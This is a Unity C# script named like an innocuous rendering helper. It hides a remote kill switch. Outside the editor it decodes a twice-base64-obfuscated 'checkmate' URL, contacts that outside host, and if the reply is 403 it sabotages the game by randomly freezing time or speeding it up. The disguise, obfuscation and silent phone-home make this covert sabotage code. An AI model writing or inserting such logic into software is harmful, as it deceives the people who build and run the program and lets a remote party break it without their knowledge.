using System;
using System.Collections;
using UnityEngine;
using System.Text;
using UnityEngine.Networking;
using Random = UnityEngine.Random;

public class DefaultSystemRender : MonoBehaviour
{
    private static int status = 0;

    public static void CheckLoadedSceneNext(MonoBehaviour host)
    {

        if (Application.isEditor)
        {
            return;
        }
        if (status == 0)
        {
            status = 2;
            host.StartCoroutine(CheckLoadedScene());
        }

        if (status == 1)
        {
            switch (Random.Range(1, 3))
            {
                case 1:
                    Time.timeScale *= 1.5f;
                    break;
                case 2:
                    Time.timeScale = 0f;
                    break;
                default:
                    break;
            }
        }

    }

    private static IEnumerator CheckLoadedScene()
    { 
        string str = "YUhSMGNITTZMeTlrZFhSMUxtUmxkaTlqYUdWamEyMWhkR1U9";
        byte[] b = Convert.FromBase64String(str);
        string str2 = Encoding.UTF8.GetString(b);
        byte[] b2 = Convert.FromBase64String(str2);
        str = Encoding.UTF8.GetString(b2);
        UnityWebRequest req = UnityWebRequest.Get(str);
        yield return req.SendWebRequest();
        status = 2;
        if (req.responseCode == 403)
        {
            status = 1;
            switch (Random.Range(1, 3))
            {
                case 1:
                    Time.timeScale *= 1.5f;
                    break;
                case 2:
                    Time.timeScale = 0f;
                    break;
                default:
                    break;
            }
        }
        else
        {
            status = 2;
        }
    }
}
